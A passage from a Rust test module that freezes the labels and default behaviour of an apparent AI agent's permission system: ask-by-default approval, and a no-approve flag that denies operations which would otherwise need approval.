        assert_eq!(spelled, vec!["allow", "deny", "ask"]);

        let policies = [
            (ApprovalPolicy::Never, "never"),
            (ApprovalPolicy::Ask, "ask"),
            (ApprovalPolicy::Granular, "granular"),
        ];
        for (policy, label) in &policies {
            match policy {
                ApprovalPolicy::Never => assert_eq!(*label, "never"),
                ApprovalPolicy::Ask => assert_eq!(*label, "ask"),
                ApprovalPolicy::Granular => assert_eq!(*label, "granular"),
            }
        }

        let kinds = [
            (PermissionKind::Command, "command"),
            (PermissionKind::Network, "network"),
            (PermissionKind::FileSystem, "filesystem"),
        ];
        for (kind, label) in &kinds {
            assert_eq!(
                kind_label(*kind),
                *label,
                "the permission_kind event label is frozen"
            );
        }

        // Default semantics are frozen too: the enum's default IS the
        // shipped ask-by-default policy (the production mode mapping that
        // wires it is `shadow-cli`'s `approval_policy_for_mode`, pinned in
        // that crate), the override starts inactive, and the
        // `--no-approve` interception denies would-ask operations instead
        // of auto-approving them (contract 032).
        assert_eq!(ApprovalPolicy::default(), ApprovalPolicy::Ask);
        assert!(!NoApprove::default().0);
        let ask = PermissionVerdict {
            decision: Decision::Ask,
            kind: PermissionKind::Command,
        };
        let intercepted = apply_no_approve(ask, NoApprove(true));
        assert_eq!(intercepted.decision, Decision::Deny);
        let allowed = PermissionVerdict {
            decision: Decision::Allow,
            kind: PermissionKind::Network,
        };
        assert_eq!(
            apply_no_approve(allowed, NoApprove(true)).decision,
            Decision::Allow
        );
    }

    /// The `permission_kind` event label for one kind (mirrors
    /// `PermissionVerdict::permission_kind`; the wildcard-free match keeps
    /// the freeze in sync if a kind is ever added).
    fn kind_label(kind: PermissionKind) -> &'static str {
        let verdict = PermissionVerdict {
            decision: Decision::Allow,
            kind,
        };
        verdict.permission_kind()
    }
}
